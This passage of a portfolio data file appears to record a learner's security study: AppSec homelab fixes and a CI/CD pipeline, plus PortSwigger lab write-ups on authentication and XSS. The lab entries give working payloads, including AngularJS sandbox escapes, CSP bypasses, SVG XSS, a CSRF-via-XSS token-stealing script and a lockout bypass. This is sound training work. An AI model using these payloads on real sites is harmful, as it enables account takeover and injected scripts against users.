      'All four seeded vulnerabilities are fixed now, each with a before/exploit/fix/re-test story. This is the one I\'m most likely to bring up in an interview, not because the fix itself is exotic, but because of what broke along the way: a structural C# mistake, a missing-return compile error, and an EnsureCreated/WAL-file trap that had nothing to do with the security logic at all. Debugging "why does the fix not seem to be working" turned out to be as much the job as writing the fix in the first place.',
    ],
    codeSnippets: [
      {
        label: 'AuthController.cs - before (plaintext comparison in SQL)',
        code: 'var sql = "SELECT Id, Username FROM Users WHERE Username = @Name AND Password = @Password";\n// ...\nif (reader.Read())\n{\n    return Ok(new { username = reader["Username"].ToString(), message = "Login successful" });\n}\nreturn Unauthorized(new { message = "Invalid credentials" });',
      },
      {
        label:
          'AuthController.cs - after (lookup by username, verify hash in C#)',
        code: 'var sql = "SELECT Id, Username, PasswordHash FROM Users WHERE Username = @Name";\n// ... nameParam bound, no password parameter ...\nif (reader.Read())\n{\n    var storedHash = reader["PasswordHash"].ToString();\n    var hasher = new PasswordHasher<User>();\n    var result = hasher.VerifyHashedPassword(new User(), storedHash, request.Password);\n    if (result == PasswordVerificationResult.Success)\n    {\n        return Ok(new { username = reader["Username"].ToString(), message = "Login successful" });\n    }\n}\nreturn Unauthorized(new { message = "Invalid credentials" });',
      },
      {
        label: 'SeedData.cs - hashing at seed time',
        code: 'var hasher = new PasswordHasher<User>();\nvar admin = new User { Username = "administrator" };\nadmin.PasswordHash = hasher.HashPassword(admin, "admin123");\nvar wiener = new User { Username = "wiener" };\nwiener.PasswordHash = hasher.HashPassword(wiener, "peter");\ndb.Users.AddRange(admin, wiener);',
      },
    ],
    screenshots: [
      'Homelab/HomeLabPasswordFix1.webp',
      'Homelab/HomeLabPasswordFix2.webp',
      'Homelab/HomeLabPasswordFix3.webp',
      'Homelab/HomeLabPasswordFix4.webp',
    ],
    tools: ['.NET / C#', 'ASP.NET Core Identity', 'SQLite', 'curl'],
    tags: [
      'AppSec homelab',
      'cryptographic failures',
      'password hashing',
      'PBKDF2',
      'OWASP Top 10',
    ],
    links: [
      {
        label: 'appsec-homelab repo',
        url: 'https://github.com/charles-goodsir/appsec-homelab',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-15-readme-audit-xss-reverify',
    date: '2026-09-16',
    category: 'AppSec Homelab',
    title: 'Auditing the README against the code, and re-proving the XSS fix',
    workedOn: [
      "Checked the homelab README's vulnerability claims against the actual code and found it had gone stale: both seeded SQLi bugs were already fixed (in earlier sessions) but still listed as live exploits, and the reflected XSS claim didn't hold up either - the code was already safe JSX text interpolation, not the raw-HTML render the README described",
      'Reintroduced a genuine XSS (dangerouslySetInnerHTML) to get a clean, current repro instead of relying on an old screenshot',
      "Confirmed the exploit live: <img src=x onerror=alert('XSS')> rendered as a real <img> tag and fired the alert",
      'Reverted to JSX text interpolation and re-tested the identical payload - renders as inert text, no execution',
      "Rewrote the README's vulnerability table and exploit section to match what the code does now",
    ],
    body: [
      "Before starting on anything new, went back through the README with a critical eye, since a couple of the claims in it dated from mid-fixes I'd since finished and never looped back to document. Both AuthController.cs and ProductsController.cs SQLi were already parameterized (Entries 11 and 12), but the README's 'Demonstrated exploits' section still gave working payloads for both, as if they'd still open a way in. Worse than a bug: it's a claim a technical reader could disprove in thirty seconds.",
      "The XSS entry was similar but slightly different - the code was already back to safe {submittedQuery} interpolation, which is correct, but the README had also picked up a fabricated detail along the way: a note claiming the nginx CSP blocks the exploit payload. There was never a live bug for that CSP to be blocking - React escapes JSX text by default regardless of CSP. That line was documenting a fix for a problem that wasn't there.",
      "Rather than just correct the wording from memory, wanted current, provable evidence instead of relying on an old screenshot. Put dangerouslySetInnerHTML back into ProductSearch.tsx, ran the app, and fired <img src=x onerror=alert('XSS')> at the search box. It rendered as a real image element in the DOM (broken-icon and all) and the onerror handler executed - confirmed both visually and in the console.",
      "Reverted the component to plain JSX text interpolation and ran the identical payload again. This time it came back as literal text - You searched for: <img src=x onerror=alert('XSS')> - printed on the page, not parsed. Console showed no script execution on the reload. Same bug class as Entry 13, now re-verified against the current code instead of taken on faith.",
      "Rewrote the README's vulnerability table to carry a Status column (Fixed / Open) and replaced the exploit section with an honest before -> exploit -> fix -> re-test writeup for all three bugs, dropping the incorrect CSP claim entirely. Plaintext password storage in SeedData.cs is the one item still open.",
      'Small lesson worth keeping: a fixed vulnerability is only as credible as the docs describing it. Docs drift from code the moment you stop re-checking them against it - worth treating a README claim about security behaviour the same as a test assertion, something that can go stale and needs re-running, not just written once.',
    ],
    codeSnippets: [
      {
        label:
          'Product search result - before (dangerouslySetInnerHTML, reintroduced for this exercise)',
        code: '<p\n  dangerouslySetInnerHTML={{\n    __html: `You searched for: ${submittedQuery}`,\n  }}\n/>',
      },
      {
        label: 'Product search result - after (JSX text interpolation)',
        code: '<p>You searched for: {submittedQuery}</p>',
      },
    ],
    tools: ['React', 'JSX', 'Chrome DevTools'],
    tags: [
      'AppSec homelab',
      'XSS',
      'reflected XSS',
      'output encoding',
      'documentation',
    ],
    links: [
      {
        label: 'appsec-homelab repo',
        url: 'https://github.com/charles-goodsir/appsec-homelab',
      },
    ],
  },
  {
    id: 'appsec-homelab-entry-14-cicd-pipeline',
    date: '2026-09-11',
    category: 'AppSec Homelab',
    milestone: true,
    title:
      'Building a real CI/CD security pipeline (and chasing a moving IP address)',
    workedOn: [
      'Rebuilt the appsec-homelab GitHub Actions workflow from one Semgrep job into a staged, gated pipeline: secrets, sast, build, dependency-scan, and test running in parallel with needs: encoding the real dependency graph',
      'Hardened the workflow itself: SHA-pinned actions, least-privilege permissions per job, SARIF upload to the Security tab, a concurrency group to cancel stale runs',
      'Added a real deployment gate: build -> deploy-staging -> deploy-prod, with deploy-prod tied to a GitHub production Environment that requires a human reviewer to approve before anything ships',
      "Chased a connection-refused error through firewall rules, fail2ban, and iptables before finding the actual cause: the mini PC's Wi-Fi adapter has no fixed IP and DHCP had re-leased a different address",
      'Added dependency scanning (dotnet list package --vulnerable, npm audit) with Dependabot on both ecosystems and on the pinned GitHub Actions, Trivy container scanning left report-only pending a baseline, and DAST run over the same SSH connection as the deploy since the mini PC is LAN-only',
      "Added a nightly cron run, a summary job that reads every other job's result into one pass/fail table, and a Mermaid pipeline diagram in the README",
    ],
    body: [
      'Went into this session wanting one thing to stop being a soft spot in interviews: a true, specific answer to "have you worked with a deployment gate" instead of a textbook one. AppSec Homelab already had a vulnerable app and a single-job Semgrep scan. The goal was to turn that one script into something that actually behaves like a CI/CD security pipeline - staged, gated, and evidenced.',
      'Where it started: security.yml was one job - pull the Semgrep container, run semgrep ci, done. Fine for "I ran a scanner once", not enough for "I built a pipeline".',
      "Phase 1 was structure before scope. Split the single job into named, parallel ones: secrets (gitleaks), sast (Semgrep), build, dependency-scan, test. Independent jobs run concurrently now instead of accidentally serially, and needs: encodes the actual dependency graph - test can't run until build succeeds.",
      'Alongside that: SHA-pinned actions, since a mutable tag like actions/checkout@v4 could have its target moved if the maintainer\'s account were ever compromised, running malicious code with my secrets in scope on the next push - pinning to a commit SHA makes that impossible, paired with Dependabot\'s github-actions ecosystem (added in Phase 3) so the pins still get updated, just via a reviewed PR instead of silently. Least-privilege permissions: read-only at the workflow level by default, with only the sast job elevated to security-events: write because it needs to upload SARIF - the same principle as scoping an IAM role, so a compromised step\'s blast radius is "can read the repo", not "can push to main". SARIF upload to the Security tab so Semgrep findings show up as first-class, dismissible findings instead of buried log output. A concurrency group so a second push cancels a stale run in flight.',
      "Phase 2 was the part I actually wanted: build -> deploy-staging -> deploy-prod, with deploy-prod tied to a GitHub production Environment that has a required-reviewer protection rule. When the pipeline reaches that job it pauses - nothing ships to production until a human clicks approve in the UI. That pause is the deployment gate, the same mechanism Azure DevOps release pipelines are built around, just GitHub's version of it, and now I have a working one I can screenshot rather than describe in the abstract. deploy-staging SSHes into the mini PC and runs docker compose up -d --build, reusing the infrastructure already built for the DAST target rather than standing up a second environment from scratch.",
      "Getting the SSH key wired up ate the most time, and the reason was a good lesson on its own. The mini PC's Wi-Fi adapter doesn't have a fixed IP, and DHCP was re-leasing a different address between the moment I checked sshd status and the moment I tried to connect. Chased \"connection refused\" through firewall rules, fail2ban ban lists, and iptables tables that were all completely correct, because the real problem was one layer up - I was connecting to an address the machine wasn't on anymore. The fix was dumb in hindsight: ip addr show on the target, twice, a few minutes apart, showed two different IPs. Stopped trusting the IP written down in DEPLOY.md, re-checked it live, and the SSH connection worked first try with no firewall or fail2ban change needed.",
      "The proper fix is a DHCP reservation on the router so the mini PC always gets the same lease. I don't have router admin access right now, so that's parked as a known gap with a documented workaround (a static IP set with nmcli on the host itself) rather than something forced through. Worth keeping as a general debugging habit: when every layer you check comes back clean, check whether you're even checking the right target.",
      'Secrets went into the staging GitHub Environment specifically, not the repo-wide secrets store - environment-scoped secrets are only visible to jobs that declare environment: staging, so the production approval gate actually protects something. A repo-level secret would be visible to deploy-prod regardless of whether anyone approved it, which defeats the point of having the gate at all.',
      "Phase 3 added depth. Dependency scanning: dotnet list package --vulnerable --include-transitive for NuGet, npm audit --audit-level=high for the frontend, plus Dependabot enabled on both ecosystems and on the pinned GitHub Actions, so vulnerable dependencies surface as PRs instead of silent drift. Container scanning with Trivy builds both Docker images fresh and scans the filesystem inside each - OS packages and dependencies baked into the final layer, which source-level SAST and SCA structurally cannot see. Left it report-only (exit-code: 0) deliberately: I don't yet know this repo's baseline, and failing the build on an unreviewed first run would just block every deploy on noise. Triage first, tighten the gate second.",
      "DAST had an interesting constraint: the mini PC is LAN-only by design, never exposed to the internet, so a GitHub-hosted runner physically can't reach it. Rather than standing up a self-hosted runner, ran ZAP through the same SSH connection used for the deploy, so the scan executes on the LAN side where the target is actually reachable, then SCP the HTML report back and attach it to the workflow run as a downloadable artifact. Good enough for now - a self-hosted runner on the mini PC is the more correct long-term answer if DAST needs to become its own independent job.",
      "Phase 4 was making results visible without digging through logs. A nightly cron run, because dependency advisories update daily and a package clean yesterday can have a new CVE today with zero code changes on my end. A summary job with if: always() that reads every other job's result via needs.* and writes a pass/fail table to the run's $GITHUB_STEP_SUMMARY, so the pipeline's outcome is one glance instead of eight job logs. A Mermaid pipeline diagram in the README, which GitHub renders natively with no image asset needed, showing the parallel gates feeding staging, DAST folded into that stage, and the required-reviewer pause before production.",
    ],
    screenshots: ['Homelab/HomeLabCICD1.webp'],
    tools: [
      'GitHub Actions',
      'Semgrep',
      'gitleaks',
      'Trivy',
      'OWASP ZAP',
      'Dependabot',
      'Docker Compose',
      'SSH',
    ],
    tags: [
      'AppSec homelab',
      'CI/CD pipeline',
      'deployment gate',
      'SCA',
      'container scanning',
      'DAST',
      'least privilege',
      'SHA pinning',
    ],
    links: [
      {
        label: 'appsec-homelab repo',
        url: 'https://github.com/charles-goodsir/appsec-homelab',
      },
    ],
  },
  {
    id: 'portswigger-auth-labs-1-5',
    date: '2026-09-08',
    category: 'PortSwigger Labs',
    title:
      'Authentication labs 1-5 (username enumeration, 2FA bypass, password reset logic)',
    workedOn: [
      'Started the PortSwigger Authentication path, Labs 1 to 5',
      'Labs 1, 4, 5: username enumeration - by response text, by a subtly different error message, and by response timing',
      'Lab 2: 2FA bypass by navigating straight to the post-login page',
      'Lab 3: password reset with a token that does not change, reused against another account',
    ],
    body: [
      'New topic after finishing XSS. Authentication labs are less about payload craft and more about logic flaws and Burp Intruder workflow: enumerate usernames, then passwords, off small differences in the responses.',
      'Intruder came up in almost every lab here. Lab 1 I fumbled the setup - pasted the whole username=root string into the payload position instead of just the value, so the parameter never varied. Marked the insertion point properly and the wordlist ran fine after that.',
      'Lab 5 was the longest. Timing-based enumeration needs enough samples per request to see the signal over the noise, and then there is a second step: the account lockout. Got past it by adding an X-Forwarded-For header with a junk value so each attempt looked like it came from a new IP.',
    ],
    labs: [
      {
        title: 'Lab 1: Username enumeration via different responses',
        notes: [
          'Logged in with a bad username, intercepted the request in Burp, sent it to Intruder as a Sniper attack over the lab username list.',
          'First run did nothing useful - I had pasted username=root into the payload marker instead of just the value, so the parameter never changed. Fixed the insertion point to wrap only the username value.',
          'Looking for a response that is a different length or status from the rest. albuquerque came back longer, with an "Incorrect password" message instead of "Invalid username", so that is the valid username.',
          'Second Intruder run with albuquerque fixed and the password list as the payload. The right password returns a 302 instead of 200.',
        ],
        solution: 'Username: albuquerque\nPassword: mustang',
        status: 'completed',
        screenshots: ['Burp/Lab1Authentication.webp'],
      },
      {
        title: 'Lab 2: 2FA simple bypass',
        notes: [
          'Logged into my own account first and noted the flow: after the login step the app goes to the 2FA code page, then to /my-account.',
          'Logged in as the victim (carlos) with known credentials, got to the 2FA prompt, then changed the URL straight to /my-account.',
          'The app never checks that the 2FA step was actually completed, so it lets you in.',
        ],
        solution:
          'After reaching the 2FA prompt, navigate directly to /my-account.',
        status: 'completed',
        screenshots: ['Burp/Lab2Authentication.webp'],
      },
      {
        title: 'Lab 3: Password reset broken logic',
        notes: [
          'Requested a password reset for my own account and watched the flow in Burp. The reset token in the URL does not change between requests.',
          'Requested a reset for carlos, took the reset POST into Repeater, and swapped the username to carlos while keeping a valid token, with a password of my choice.',
          'The reset went through - the token is not tied to the account it was issued for, so a token from any reset request works for any username.',
        ],
        solution:
          'POST to the reset endpoint with temp-forgot-password-token=<any valid token>&username=carlos&new-password-1=test&new-password-2=test',
        status: 'completed',
        screenshots: ['Burp/Lab3Authentication.webp'],
      },
      {
        title: 'Lab 4: Username enumeration via subtly different responses',
        notes: [
          'Same idea as Lab 1 but the responses are almost identical. Used the Intruder grep-extract feature to pull the error message out of each response so small differences show in the results table.',
          'One response had a slightly longer warning message than the rest - the kind of thing that is easy to miss without the extract column. That username was valid.',
          'Ran the password list against it to finish.',
        ],
        solution: 'Username: Agenda\nPassword: Access',
        status: 'completed',
        screenshots: ['Burp/Lab4Authentication.webp'],
      },
      {
        title: 'Lab 5: Username enumeration via response timing',
        notes: [
          'The app checks the password even for invalid usernames, but a valid username with a very long password takes measurably longer to respond. Sent an over-long password and enumerated usernames by response time.',
          'This needs several requests per username to separate the signal from network jitter, so it was slow on the free version.',
          'After extracting the username and password there was still an account lockout to get past. Intercepted the login, set the stolen username and password, and added X-Forwarded-For: 888 so the request looked like it came from an unblocked IP. Forwarded it, turned off intercept, and the login went through.',
        ],
        solution:
          'Username: vagrant\nPassword: moon\n\nAccount lockout bypassed with an X-Forwarded-For header on the login request.',
        status: 'completed',
        screenshots: ['Burp/Lab5Authentication.webp'],
      },
    ],
    tools: ['Burp Suite', 'Burp Intruder', 'Burp Repeater', 'Web Browser'],
    tags: [
      'Authentication',
      'username enumeration',
      'Burp Intruder',
      '2FA bypass',
      'password reset',
      'response timing',
      'X-Forwarded-For',
    ],
    links: [
      {
        label: 'Authentication vulnerabilities',
        url: 'https://portswigger.net/web-security/authentication',
      },
    ],
  },
  {
    id: 'portswigger-xss-labs-25-30',
    date: '2026-09-07',
    category: 'PortSwigger Labs',
    milestone: true,
    title: 'Cross-Site Scripting (XSS) labs 25-30: XSS path complete',
    workedOn: [
      'Finished the XSS path with the expert-level labs, 25 to 30',
      'Labs 25-26: AngularJS sandbox escapes, one straight from the URL and one via the exploit server past a CSP',
      'Labs 27-28: an SVG animate href on a blocked-attribute lab, and a JavaScript URL with characters stripped',
      'Lab 29 (strict CSP + dangling markup): not completed - the target email updates but the lab never marks done, even with the official solution',
      "Lab 30 (CSP bypass): got a script past the CSP by injecting a script-src-elem 'unsafe-inline' directive through a second parameter",
    ],
    body: [
      'Last XSS session. These are labelled expert, but most were quicker than the practitioner filter-evasion labs from the last couple of days - several came down to a single crafted URL.',
      'The AngularJS ones (25 and 26) are sandbox escapes: Angular used to sandbox template expressions, and these labs use the known bypasses for specific versions. Did them as code-alongs, since the payloads are version-specific artefacts rather than something to reason out from scratch.',
      'Lab 29 ate the time. It is a dangling-markup attack under a strict CSP: no script execution, so instead you inject an unclosed tag that captures the rest of the page into an attribute that gets sent to an attacker server. I got the email field to update to the right value, followed the community notes and the official solution, and the lab still would not register as complete. Left it unsolved. Everything else in the path is done.',
      'That closes XSS, the biggest topic on the list, and it has been most of two weeks. Next is Authentication.',
    ],
    labs: [
      {
        title:
          'Lab 25: Reflected XSS with AngularJS sandbox escape without strings',
        notes: [
          'First expert-level lab, expected a big step up.',
          "It was not - the whole thing is one URL. The payload uses Angular's orderBy filter and String.fromCharCode to build the alert call with no string literals, since string literals are what the sandbox blocks.",
          'Manipulating the search param directly was enough, no exploit server needed.',
        ],
        solution:
          'https://LAB-ID.web-security-academy.net/?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1',
        status: 'completed',
      },
      {
        title: 'Lab 26: Reflected XSS with AngularJS sandbox escape and CSP',
        notes: [
          'Same class as 25 but with a CSP in place, so the payload has to come via the exploit server.',
          'The Angular payload uses ng-focus and the orderBy filter to reach alert(document.cookie); the #x fragment focuses the injected input on load to trigger ng-focus.',
          'Delivered as a script that sets location to the crafted lab URL.',
        ],
        solution:
          "<script>\nlocation='https://LAB-ID.web-security-academy.net/?search=%3Cinput%20id=x%20ng-focus=$event.composedPath()|orderBy:%27(z=alert)(document.cookie)%27%3E#x';\n</script>\n\nDelivered from the exploit server.",
        status: 'completed',
      },
      {
        title:
          'Lab 27: Reflected XSS with event handlers and href attributes blocked',
        notes: [
          'The search filter blocks event handlers and href, so onerror / onclick / javascript: href are all out.',
          'What is allowed: svg, a, animate, and the text element. The move is an svg a with an animate that sets the anchor href to a javascript: URL, plus a text element for the victim to click.',
          'First attempt did not work. Went back through it: attributename needed to be attributeName (SVG is case-sensitive), and the text element needed real x and y coordinates to be visible and clickable.',
          'Fixed the casing and coordinates and the "Click me" text fired the alert.',
        ],
        solution:
          'LAB-ID.web-security-academy.net/?search=<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a>\n\n(URL-encoded in the search param.)',
        status: 'completed',
        screenshots: ['Burp/Lab27XSS.webp'],
      },
      {
        title:
          'Lab 28: Reflected XSS in a JavaScript URL with some characters blocked',
        notes: [
          'The value is reflected into a javascript: URL with several characters blocked, so the payload has to avoid them.',
          'Attacked the postId param directly. The payload closes the surrounding context and uses an arrow function plus throw / onerror to reach alert without the blocked characters, then repairs the trailing syntax with toString and window+empty-string.',
        ],
        solution:
          'post?postId=5&%27},x=x=%3E{throw/**/onerror=alert,1337},toString=x,window%2b%27%27,{x:%27',
        status: 'completed',
      },
      {
        title:
          'Lab 29: Reflected XSS protected by very strict CSP, with dangling markup attack',
        notes: [
          'Strict CSP means no script execution at all. The attack is dangling markup: inject an unclosed tag whose attribute swallows the rest of the markup up to the next matching quote, carrying a sensitive value off to an attacker URL.',
          'Injecting normal scripts into the email change does nothing, but appending markup to an email value and submitting is accepted - test@test.com"><img src= onerror=alert(1)> gets stored, and the page looks vulnerable even though nothing executes.',
          'Tried delivering it via my-account?email=... directly, and via the exploit server with a formaction button that posts to the exploit server on click.',
          "The email field updates to the injected value every time, but the lab never registers as solved. Worked through the community notes and PortSwigger's own solution and got the same result - email changes, lab stays incomplete.",
          'Leaving this one unsolved. Possibly a lab-state or delivery-timing issue on my setup rather than the payload.',
        ],
        solution:
          'Not solved. Dangling-markup payload updates the target email as expected, but the lab does not complete, including with the official solution. Revisit later.',
        status: 'blocked',
      },
      {
        title: 'Lab 30: Reflected XSS protected by CSP, with CSP bypass',
        notes: [
          'Final lab. The CSP is built from a request parameter, which means it can be tampered with.',
          "Added a second parameter that injects script-src-elem 'unsafe-inline' into the policy, re-permitting inline script, then put a normal script alert(1) in the search.",
        ],
        solution:
          "?search=<script>alert(1)</script>&token=;script-src-elem 'unsafe-inline'\n\n(URL-encoded.)",
        status: 'completed',
      },
    ],
    tools: ['Burp Suite', 'Web Browser', 'Chrome DevTools'],
    tags: [
      'XSS',
      'reflected XSS',
      'AngularJS',
      'sandbox escape',
      'CSP bypass',
      'dangling markup',
      'SVG',
      'exploit server',
    ],
    links: [
      {
        label: 'Cross-site scripting (XSS)',
        url: 'https://portswigger.net/web-security/cross-site-scripting',
      },
    ],
  },
  {
    id: 'portswigger-xss-labs-21-24',
    date: '2026-09-07',
    category: 'PortSwigger Labs',
    title:
      'Cross-Site Scripting (XSS) labs 21-24 (template literal, cookie/password theft, CSRF via XSS)',
    workedOn: [
      'Near the end of the XSS path, Labs 21 to 24 - moving from injection mechanics into what XSS is actually for',
      'Lab 21: reflected XSS into a template literal, triggered with ${} instead of a tag or quote breakout',
      'Labs 22-23: cookie theft and password capture - both built around Burp Collaborator (Pro). Skipped 22; attempted the Collaborator-free version of 23 and could not get it to complete. Both parked for a Burp Pro trial',
      "Lab 24: using XSS to run a CSRF attack - reading the victim's CSRF token and changing their email. Completed",
    ],
    body: [
      'These four are the turn from "can I get an alert to fire" to "what does an attacker do with that". Lab 21 is the last of the pure injection-mechanics labs; 22 to 24 are exfiltration and account takeover.',
      'The Pro wall is real here. Labs 22 and 23 are built around Burp Collaborator for catching stolen data out of band, and that is Professional-only. 23 has a documented Collaborator-free method that drops the data into a second blog comment, but I could not get it to complete even after fixing an obvious bug in the code-along script. Parking both until I can run a Burp Pro trial rather than pretending they are done.',
      "Lab 24 did work, and it is the one that clicked conceptually. The injected script silently GETs /my-account, pulls the CSRF token out of the response with a regex, then POSTs to /my-account/change-email with that token. It is same-origin, so the token is readable and the request is trusted. XSS bypasses CSRF protection entirely because the malicious request now comes from the site's own page.",
    ],
    labs: [
      {
        title:
          'Lab 21: Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped',
        notes: [
          "Searched p3p and checked the DOM. It shows up twice - once in the search message and once in a script, inside a template literal: var message = `0 search results for 'p3p'`.",
          'Every breakout character is Unicode-escaped: angle brackets, both quote types, backslash, backtick. So no closing the string and no opening a tag.',
          'A template literal evaluates ${ } as JavaScript, and the braces are not escaped. Searching ${alert(1)} runs it directly.',
        ],
        solution: '${alert(1)}',
        status: 'completed',
      },
      {
        title: 'Lab 22: Exploiting cross-site scripting to steal cookies',
        notes: [
          "The goal is a real attack: stored XSS in the blog comments to exfiltrate another user's session cookie and reuse it.",
          'The exfiltration step sends the cookie to an attacker-controlled endpoint, which the lab expects to be Burp Collaborator - a Professional feature.',
          'No Collaborator-free path documented for this one, so skipped.',
        ],
        solution:
          'Not attempted - requires Burp Suite Professional (Collaborator/OAST).',
        status: 'blocked',
      },
      {
        title: 'Lab 23: Exploiting cross-site scripting to capture passwords',
        notes: [
          'Same idea as 22 but capturing an auto-filled username and password rather than a cookie.',
          'PortSwigger documents a Collaborator-free version: inject a script that reads the credential fields and posts them back as a new blog comment, so the data lands somewhere I can read without an external listener.',
          'Worked through the code-along - a script that grabs the csrf token and the username/password fields, builds a FormData, and fetches POST /post/comment with them.',
          'Could not get it to fire. Retraced it step by step and asked Claude for a tip, still nothing.',
          'Spotted that the code-along script calls document.getElementByName, which is not a real DOM method - it is document.getElementsByName (plural). Fixed that and re-ran it, and the lab still would not complete. Something else is off, either in my payload or the lab state.',
          'Parking this one alongside Lab 22. Both are worth coming back to on a Burp Pro trial, where the intended Collaborator-based solution removes the moving parts.',
        ],
        solution:
          'Not solved. Attempted the Collaborator-free comment-drop method as a code-along, including after fixing document.getElementByName to getElementsByName; the lab did not complete. Revisit with Burp Collaborator.',
        status: 'blocked',
      },
      {
        title: 'Lab 24: Exploiting XSS to bypass CSRF defenses',
        notes: [
          'XSS used to carry out a CSRF attack: submit a state-changing request as the victim, from the page they already trust.',
          'Back on the blog post, using a script tag in a comment.',
          'The script GETs /my-account, pulls the CSRF token out of the response with a regex on name="csrf" value="(\\w+)", then POSTs to /my-account/change-email with that token and an attacker-controlled email.',
          'Ran it as a code-along. It submitted and completed the lab. Every user who views the page now hands their email change to the address I set, and from there the attacker can trigger a password reset.',
          'The point: CSRF tokens do not help when the attacker has XSS. A same-origin script can read the token and send the request itself.',
        ],
        solution:
          "<script>\nvar req = new XMLHttpRequest();\nreq.onload = handleResponse;\nreq.open('get','/my-account',true);\nreq.send();\nfunction handleResponse() {\n    var token = this.responseText.match(/name=\"csrf\" value=\"(\\w+)\"/)[1];\n    var changeReq = new XMLHttpRequest();\n    changeReq.open('post', '/my-account/change-email', true);\n    changeReq.send('csrf='+token+'&email=test@test.com')\n};\n</script>",
        status: 'completed',
      },
    ],
    tools: ['Burp Suite', 'Web Browser', 'Chrome DevTools'],
    tags: [
      'XSS',
      'reflected XSS',
      'stored XSS',
      'template literals',
      'cookie theft',
      'CSRF',
      'exploit server',
      'Burp Collaborator',
    ],
    links: [
      {
        label: 'Cross-site scripting (XSS)',
        url: 'https://portswigger.net/web-security/cross-site-scripting',
      },
    ],
  },
  {
    id: 'portswigger-xss-labs-15-20',
    date: '2026-09-06',
    category: 'PortSwigger Labs',
    title:
      'Cross-Site Scripting (XSS) labs 15-20 (custom tags, SVG, canonical link, JS string escaping, stored onclick)',
    workedOn: [
      'Kept going on the XSS path, Labs 15 to 20 - all filter and encoding evasion',
      'Labs 15-16: filters that block every standard tag - a custom element with onfocus, and the SVG animatetransform / onbegin combo, both found with Intruder',
      'Lab 17: reflected XSS into a canonical link tag with no visible input, made clickable with accesskey',
      'Labs 18-19: reflected XSS into a JavaScript string with the quote and backslash escaped - breaking out with </script>, then with a trailing comment',
      'Lab 20: the stored version, using the comment website field and HTML entities to get past blocked characters',
    ],
    body: [
      'Second XSS session today. These six are all filter evasion: the injection point is obvious, the work is finding what the WAF or the encoding actually lets through.',
      'Intruder came out again for 15 and 16, same method as Lab 14 - fire the cheatsheet at the filter and watch for 200s, first for tags then for event handlers. Slow on the free version but it is the only way through when the allowed set is small.',
      'Lab 17 taught me something new. There is no search box - the value is reflected into a <link rel="canonical"> tag in the head that the user never sees. accesskey binds the injected onclick to a keypress, so the exploit works by getting the victim to press a key rather than click a visible element.',
    ],
    labs: [
      {
        title:
          'Lab 15: Reflected XSS into HTML context with all tags blocked except custom ones',
        notes: [
          'The WAF blocks every standard tag - anything in the search comes back as a JSON error saying the tag is not allowed.',
          'A custom element gets through. A custom tag with an alert works when loaded directly, but that is not the lab - it wants the alert to fire for a victim via the exploit server.',
          'The payload shape: a custom tag with onfocus=alert(document.cookie), plus id and tabindex so the element is focusable and has a fragment target.',
          'Sent it through the search and it was not blocked.',
          'From the exploit server, a script that sets location to the lab search URL with the payload, ending in #x so the browser focuses the element with id x on load and fires onfocus.',
        ],
        solution:
          '<script>\nlocation = "https://LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Dalert%28document.cookie%29%20tabindex=1%3E#x";\n</script>\n\nDelivered from the exploit server.',
        status: 'completed',
        screenshots: ['Burp/Lab15XSS.webp'],
      },
      {
        title: 'Lab 16: Reflected XSS with some SVG markup allowed',
        notes: [
          'Standard tags blocked again. Back to Intruder with the tag list.',
          'svg and animatetransform both return 200. animatetransform lives inside svg - note to self.',
          'Then a second Intruder run over event handlers to find one the WAF allows.',
          'onbegin returns 200. animatetransform fires onbegin when its animation starts, so no user interaction is needed.',
        ],
        solution: "<svg><animatetransform onbegin='alert(1)'>",
        status: 'completed',
      },
      {
        title: 'Lab 17: Reflected XSS in canonical link tag',
        notes: [
          'No visible input. The value is reflected into a <link rel="canonical"> tag in the head, which the user never sees.',
          "Attacked the URL directly. Tried ?'onclick=alert(1) - nothing happened, and the DOM showed a trailing quote left over.",
          "Used that trailing quote: ?'onclick='alert(1) closed the attribute cleanly and the onclick listener landed.",
          'The tag is not clickable in any normal way, so the trigger is an access key - accesskey binds the onclick to a keypress.',
        ],
        solution:
          "https://LAB-ID.web-security-academy.net/?'accesskey='x'onclick='alert(1)\n\nVictim presses the access key to fire it.",
        status: 'completed',
        screenshots: ['Burp/Lab17XSS.webp'],
      },
      {
        title:
          'Lab 18: Reflected XSS into a JavaScript string with single quote and backslash escaped',
        notes: [
          "Ran a unique search (p3p) and checked the DOM. It appears three times, including inside a script and an img tag: var searchTerms = 'p3p'; document.write(...).",
          'Tried to break out of the string. Adding my own backslash to escape the escaping just gets more backslashes added - the single quote and backslash are both escaped, exactly what the title says.',
          'Since the string cannot be broken, went for the script element instead: close the current script and open a new one with the alert.',
        ],
        solution: '</script><script>alert(1)</script>',
        status: 'completed',
      },
      {
        title:
          'Lab 19: Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped',
        notes: [
          'Angle brackets and double quotes HTML-encoded, single quotes escaped. Checked the DOM and saw the backslashes being added.',
          "Tried \\' + alert() - did not work.",
          "Added the trailing comment: \\' + alert()// - the // swallows the rest of the line so the leftover quote does not break the syntax. That worked.",
        ],
        solution: "\\' + alert()//",
        status: 'completed',
      },
      {
        title:
          'Lab 20: Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped',
        notes: [
          'Stored version of the same idea, so back to the comment section. A comment renders the website field as a hyperlink on the commenter name.',
          'Angle brackets, double quotes, single quotes and backslash are all blocked or escaped. HTML entities are not.',
          'Put the payload in the website field so it lands in the onclick of that link: http://foo?&apos;-alert(1)-&apos;. &apos; is the HTML entity for a single quote, which the browser decodes inside the onclick attribute, so -alert(1)- runs when the link is clicked.',
          'First try used a colon instead of the semicolon on &apos; - fixed that and it worked.',
        ],
        solution:
          'http://foo?&apos;-alert(1)-&apos;\n\nSet as the website field on a comment; fires when the name link is clicked.',
        status: 'completed',
      },
    ],
    tools: ['Burp Suite', 'Burp Intruder', 'Web Browser', 'Chrome DevTools'],
    tags: [
      'XSS',
      'reflected XSS',
      'stored XSS',
      'WAF bypass',
      'Burp Intruder',
      'SVG',
      'custom elements',
      'HTML entities',
      'exploit server',
    ],
    links: [
      {
        label: 'Cross-site scripting (XSS)',
        url: 'https://portswigger.net/web-security/cross-site-scripting',
      },
    ],
  },
  {
    id: 'portswigger-xss-labs-12-14',
